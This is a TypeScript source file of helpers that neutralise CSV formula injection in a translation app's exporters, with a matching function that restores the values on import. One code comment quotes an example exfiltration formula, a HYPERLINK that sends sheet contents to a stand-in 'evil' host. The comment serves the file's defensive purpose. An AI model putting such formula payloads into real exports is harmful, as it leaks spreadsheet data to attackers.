// Shared CSV/TSV field-safety helpers for the RFC-4180 exporters
// (csv.ts, tsv.ts, metadata-csv.ts) and their inverse for the CSV/TSV
// readers (parseCsvRows in parsers/csv-bilingual.ts).
//
// neutralizeFormulaLeader guards against CSV/formula injection: a cell value
// that starts with =, +, -, @, tab, or CR is interpreted as a live formula
// by Excel/Sheets/LibreOffice on open (e.g. a translated string of
// `=HYPERLINK("http://evil/?"&A1,"x")` can exfiltrate the sheet, or trigger
// DDE/command execution in older Excel). Cell content in this app is
// attacker-reachable — imported source text and translator-typed target
// text both flow into these exporters unmodified — so every field is
// neutralized before RFC-4180 quoting, not just ones we "expect" to be
// risky. Prefixing with a bare apostrophe is the standard mitigation
// (OWASP CSV Injection cheat sheet): spreadsheet apps treat a leading `'`
// as "force text" and hide it from the rendered cell.
const FORMULA_LEADER_CHARS = new Set(["=", "+", "-", "@", "\t", "\r"])

export function neutralizeFormulaLeader(value: string): string {
  // AQU-1311: a value that is apostrophes followed by a guarded character
  // gets one more apostrophe too, so restoreFormulaLeader gives it back
  // exactly (`'- x` exports as `''- x` and reads back as `'- x`).
  let i = 0
  while (value[i] === "'") i++
  if (i < value.length && FORMULA_LEADER_CHARS.has(value[i])) {
    return `'${value}`
  }
  return value
}

// AQU-1311: the inverse of neutralizeFormulaLeader, for reading a CSV or TSV
// back. Spreadsheets show the apostrophe as part of the cell text when they
// open a file, so an exported `'- Bonjour` would otherwise come back as
// `'- Bonjour`. Drops exactly one leading apostrophe, and only when the field
// is apostrophes followed by a guarded character: `'- Bonjour` → `- Bonjour`,
// `''- Bonjour` → `'- Bonjour`, `'Tis` stays `'Tis`.
export function restoreFormulaLeader(value: string): string {
  if (value[0] !== "'") return value
  let i = 1
  while (value[i] === "'") i++
  return i < value.length && FORMULA_LEADER_CHARS.has(value[i]) ? value.slice(1) : value
}
